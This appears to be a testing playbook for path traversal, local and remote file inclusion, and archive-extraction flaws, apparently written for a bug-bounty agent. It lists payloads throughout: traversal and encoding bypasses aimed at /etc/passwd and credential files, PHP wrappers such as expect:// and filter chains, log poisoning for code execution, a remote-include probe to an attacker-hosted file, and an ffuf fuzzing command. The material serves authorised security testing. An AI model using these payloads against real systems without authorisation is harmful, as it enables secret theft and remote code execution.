---
name: path-traversal-lfi-rfi
description: Path traversal and file inclusion testing for local/remote file access and code execution
---

# Path Traversal / LFI / RFI

Improper file path handling and dynamic inclusion enable sensitive file disclosure, config/source leakage, SSRF pivots, and code execution. Treat all user-influenced paths, names, and schemes as untrusted; normalize and bind them to an allowlist or eliminate user control entirely.

## Attack Surface

**Path Traversal**
- Read files outside intended roots via `../`, encoding, normalization gaps
- Write or create files outside intended roots, then evaluate framework-controlled resolution paths separately from direct web access

**Local File Inclusion (LFI)**
- Include server-side files into interpreters/templates

**Remote File Inclusion (RFI)**
- Include remote resources (HTTP/FTP/wrappers) for code execution

**Archive Extraction**
- Zip Slip: write outside target directory upon unzip/untar

**Normalization Mismatches**
- Server/proxy differences (nginx alias/root, upstream decoders)
- OS-specific paths: Windows separators, device names, UNC, NT paths, alternate data streams

## High-Value Targets

**Unix**
- `/etc/passwd`, `/etc/hosts`, application `.env`/`config.yaml`
- SSH keys, cloud creds, service configs/logs

**Windows**
- `C:\Windows\win.ini`, IIS/web.config, programdata configs, application logs

**Application**
- Source code templates and server-side includes
- Secrets in env dumps, framework caches

## Reconnaissance

### Surface Map

- HTTP params: `file`, `path`, `template`, `include`, `page`, `view`, `download`, `export`, `report`, `log`, `dir`, `theme`, `lang`
- Upload and conversion pipelines: image/PDF renderers, thumbnailers, office converters
- Archive extract endpoints and background jobs; imports with ZIP/TAR/GZ/7z
- Server-side template rendering (PHP/Smarty/Twig/Blade), email templates, CMS themes/plugins
- Reverse proxies and static file servers (nginx, CDN) in front of app handlers

### Capability Probes

- Path traversal baseline: `../../etc/hosts` and `C:\Windows\win.ini`
- Encodings: `%2e%2e%2f`, `%252e%252e%252f`, `..%2f`, `..%5c`, and Unicode lookalikes only where a documented conversion layer maps them to path syntax
- Normalization tests: `..../`, `..\\`, `././`, trailing dot/double dot segments; repeated decoding
- Absolute path acceptance: `/etc/passwd`, `C:\Windows\System32\drivers\etc\hosts`
- Server mismatch: `/static/..;/../etc/passwd` ("..;"), encoded slashes (`%2F`), double-decoding via upstream

## Detection Channels

### Direct

- Response body discloses file content (text, binary, base64)
- Error pages echo real paths

### Error-Based

- Exception messages expose canonicalized paths or `include()` warnings with real filesystem locations

### OAST

- For RFI or URL-capable resource loaders, a correlated callback confirms server-side resolution/fetch. It does not by itself prove inclusion or execution; use a separate response or side-effect oracle for that claim.

### Side Effects

- Archive extraction writes files unexpectedly outside target
- Verify with directory listings or follow-up reads

## Key Vulnerabilities

### Path Traversal Bypasses

**Encodings**
- Single/double URL-encoding, mixed case, UTF-16 or Unicode conversion only when present in the stack, and path normalization oddities

**Mixed Separators**
- `/` and `\\` on Windows; `//` and `\\\\` collapse differences across frameworks

**Dot Tricks**
- `....//` (double dot folding), trailing dots (Windows), trailing slashes, appended valid extension

**Absolute Path Injection**
- Bypass joins by supplying a rooted path

**Alias/Root Mismatch**
- nginx alias without trailing slash with nested location allows `../` to escape
- Try `/static/../etc/passwd` and ";" variants (`..;`)

**Upstream vs Backend Decoding**
- Proxies/CDNs decoding `%2f` differently; test double-decoding and encoded dots

### LFI Wrappers and Techniques

**PHP Wrappers**
- `php://filter/convert.base64-encode/resource=index.php` (read source)
- `zip://archive.zip#file.txt`
- `data://text/plain;base64`
- `expect://` (if enabled)

**Log/Session Poisoning**
- Inject PHP/templating payloads into access/error logs or session files then include them

**Upload Temp Names**
- Include temporary upload files before relocation; race with scanners

**Proc — locate the app before reading it**
- `/proc/self/cmdline` (the interpreter and entry script), `/proc/self/cwd/` (the app directory without knowing its path: `/proc/self/cwd/app.py`, `/proc/self/cwd/config/settings.py`), `/proc/self/status` (the uid)
- `/proc/self/environ` holds secrets: confirm it is readable by its length or first variable name, never paste values

**PHP filter chains (LFI without any file write)**
- When a path reaches `include`/`require` and `php://` is allowed, a chain of `convert.iconv.*` filters applied to any existing file (`php://temp` works) generates arbitrary bytes, so the include runs code without log poisoning or uploads. Build the chain in Python (the published technique: one iconv sequence per base64 character). Proof: a chain that emits `<?php echo 6*7;?>` and `42` in the response — **only with program permission**; otherwise report the LFI and name the escalation
- The same filters make a blind oracle (memory-exhaustion error per character) that reads files when the response never shows them: `file_get_contents`/`file()`/`hash_file` sinks become readable

**Legacy Tricks**
- Null-byte (`%00`) truncation in older stacks; path length truncation

### Template Engines

- PHP include/require; Smarty/Twig/Blade with dynamic template names
- Java/JSP/FreeMarker/Velocity; Node.js ejs/handlebars/pug engines
- Seek dynamic template resolution from user input (theme/lang/template)

### RFI Conditions

**Requirements**
- Remote includes (`allow_url_include`/`allow_url_fopen` in PHP)
- Custom fetchers that eval/execute retrieved content
- SSRF-to-exec bridges

**Protocol Handlers**
- http, https, ftp; language-specific stream handlers

**Exploitation**
- Host a minimal payload that proves code execution
- Prefer OAST beacons or deterministic output over heavy shells
- Chain with upload or log poisoning when remote includes are disabled

### Archive Extraction (Zip Slip)

- Files within archives containing `../` or absolute paths escape target extract directory
- Test multiple formats: zip/tar/tgz/7z
- Verify symlink handling and path canonicalization prior to write
- Impact: overwrite config/templates or drop webshells into served directories

**Python extraction filters:** Determine the effective `filter` and `TarFile.extraction_filter` from the installed Python runtime, caller configuration, and matching documentation; verify patch/backport status against current advisories ([documentation](https://docs.python.org/3/library/tarfile.html#extraction-filters)). Filters do not eliminate link-handling bugs: test archive link ordering and post-extraction reads for outside-file disclosure or permission/timestamp changes, separately from content overwrite ([security advisory](https://mail.python.org/archives/list/security-announce@python.org/thread/EFJWGAZJA56AKSBR2WHMHQZO7RRLZPRH/)).

### File Write to Execution

Characterize the write primitive before choosing a payload:

- create vs overwrite vs append; atomic replace vs streamed write
- absolute vs relative path; controllable directory, filename, extension, and bytes
- text encoding, newline conversion, templating, compression, or report generation applied before write
- target process permissions and whether symlinks are followed
- immediate load, hot reload, cache invalidation, restart, scheduled task, or user action required

Then inventory generic execution and influence surfaces:

- view/template search paths and implicit rendering
- module, controller, plugin, package, or class autoload directories
- application bootstrap files and language package initializers
- server/user configuration that changes handler or interpreter behavior
- job definitions, hooks, startup scripts, cron/task inputs, and CI workspace files
- logs, sessions, caches, generated sources, and compiled-template directories later included or evaluated

Do not require the malicious file to be directly web-accessible. An HTTP extension allowlist can block `/path/payload.ext` while an internal view engine, autoloader, or interpreter still opens and executes that file through a clean route. Trace public request filtering and internal file resolution as separate security boundaries.

Test search order with candidate marker files or filesystem traces. Trigger the normal route/action that causes internal resolution. Record whether the framework creates, compiles, caches, or executes the artifact and what reload condition is required.

## Testing Methodology

1. **Inventory file operations** - Downloads, previews, templates, logs, exports/imports, report engines, uploads, archive extractors
2. **Identify input joins** - Path joins (base + user), include/require/template loads, resource fetchers, archive extract destinations
3. **Probe normalization** - Separators, encodings, double-decodes, case, trailing dots/slashes
4. **Compare behaviors** - Web server vs application behavior
5. **Characterize writes** - Determine create/overwrite/append, path and byte control, permissions, and reload/trigger conditions
6. **Map resolvers** - Test template/view search paths, autoloaders, plugins, configs, jobs, and other internal consumers separately from direct file serving
7. **Escalate** - From disclosure (read) to influence (write/extract/include), then to execution through a proven resolver or interpreter

## False Positives

- In-app virtual paths that do not map to filesystem; content comes from safe stores (DB/object storage)
- Canonicalized paths constrained to an allowlist/root after normalization
- Wrappers disabled and includes using constant templates only
- Archive extractors that sanitize paths and enforce destination directories
## Pro Tips

1. Compare content-length/ETag when content is masked; read small canonical files (hosts) to avoid noise
2. Test proxy/CDN and app separately; decoding/normalization order differs, especially for `%2f` and `%2e` encodings
3. For LFI, prefer `php://filter` base64 probes over destructive payloads; enumerate readable logs and sessions
4. Validate extraction code with synthetic archives; include symlinks and deep `../` chains
5. Use minimal PoCs and hard evidence (hashes, paths). Avoid noisy DoS against filesystems
6. When direct execution is blocked, enumerate internal search paths before assuming the write is low impact

## Probe → signal

Parameters named `file`, `path`, `template`, `page`, `lang`, `doc`, `download`,
`attachment`, `include`, `folder`, `img`, and archive/import features.

| Probe | Vulnerable signal |
|---|---|
| `../../../../etc/hostname` (Linux), `..\..\..\windows\win.ini` | file content in the response |
| Depth unknown: repeat `../` up to 10; absolute path `/etc/hostname` | content at some depth |
| Filters: `....//`, `..%2f`, `%2e%2e%2f`, `..%252f`, `..%c0%af`, `..%ef%bc%8f`, `..;/` (Tomcat), `/./`, mixed `..\/` | stripped-once or decoded-later filters bypassed |
| Forced suffix (`.pdf` appended): `%00` (old PHP/Java), path truncation, `?`/`#` in URL-based loaders | suffix neutralised |
| Allowed prefix required: `/var/www/files/../../../etc/hostname`, `files/....//....//etc/hostname` | prefix check only |
| PHP wrappers: `php://filter/convert.base64-encode/resource=index.php`, `data://`, `expect://`, `phar://` | source disclosure / code execution |
| Remote include (RFI): `http://<your-host>/x.txt` | your file fetched/included (check `allow_url_include`) |
| Log/session poisoning (LFI → RCE): inject PHP into a log/session, include it | execution — **only with permission**; otherwise stop at LFI |
| Write variants: upload/extract/export with `../` in the name | file written outside the intended dir |

Wordlist: `/usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt` via `ffuf -w ... -u 'https://t/download?file=FUZZ' -mr 'root:|\[fonts\]'`.

## Real-world patterns

`search_disclosed_reports(query="arbitrary file read <feature>", vuln_class="path_traversal")`:

- GitLab #827052, #1439593, #1132378 — arbitrary file read through uploads, bulk imports and project import ($16k–$29k).
- HackerOne #1858574 — ImageMagick CVE-2022-44268 arbitrary file leak.
- Mozilla #2995025 — VPN client RCE via file write and path traversal.
- PortSwigger #2424815 — path traversal in `/cms/audioitems`.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Archives in imports.** Symlinks inside imported tar/zip archives (not removed on extraction) read arbitrary files — $29k.
- **Reference rewriting.** Features that copy referenced uploads when moving or duplicating an object (`/uploads/<secret>/<file>` with `../` in the file part).
- **Validators reading paths.** Schema validators and parsers that resolve `$ref`/include paths from user input.
- **Package registries and file names.** Package names and versions used as path segments; combine a constrained write with a race to escalate.
- **Desktop and CLI clients.** Clients that download remote files to temp paths built from server-supplied names.

## Proof standard (Baz)

- Read a harmless file (`/etc/hostname`, `/etc/passwd`, `C:\Windows\win.ini`); for impact, read **one** application file that shows sensitivity (config with secrets masked) — `exploitation/post_exploitation` file-read rules.
- `evidence_steps` http step with `expect` on file content (`root:x:0:0`), next to an in-root control request on the same endpoint.
- LFI: `php://filter` base64 of a source file. RFI: the OAST fetch. Zip slip / file write: a marker file written and read back, plus whether a normal resolver loads it (cache/reload conditions).

## Triage reality

- Rejected: traversal confined to a public static directory, reading files already public.
- Paid: arbitrary file read on the server (higher with secrets/source), file write anywhere (often critical), RCE via wrappers/poisoning.
## Tells from disclosed reports
- **File *movement* is where it pays:** moving issues between projects copied `../` paths (GitLab $20k), import pipelines (bulk import `uploads.tar.gz` symlinks, $29k), package registries (NuGet, Maven path), ZIP extraction, attachment download names.
- **Symlinks in archives** are the most reliable win on unpack features.
- **Client-side apps:** download-to-disk with relative names (Keybase, Mozilla VPN `live_reload`), Electron and desktop clients.
- **nginx alias off-by-slash** (`/static../`), mod_rewrite substitution, `%2e%2e%2f` on proxies that decode once.
- **Converters that read local files:** FFmpeg HLS, LibreOffice, wkhtmltopdf `<iframe src=file://>`, XXE.
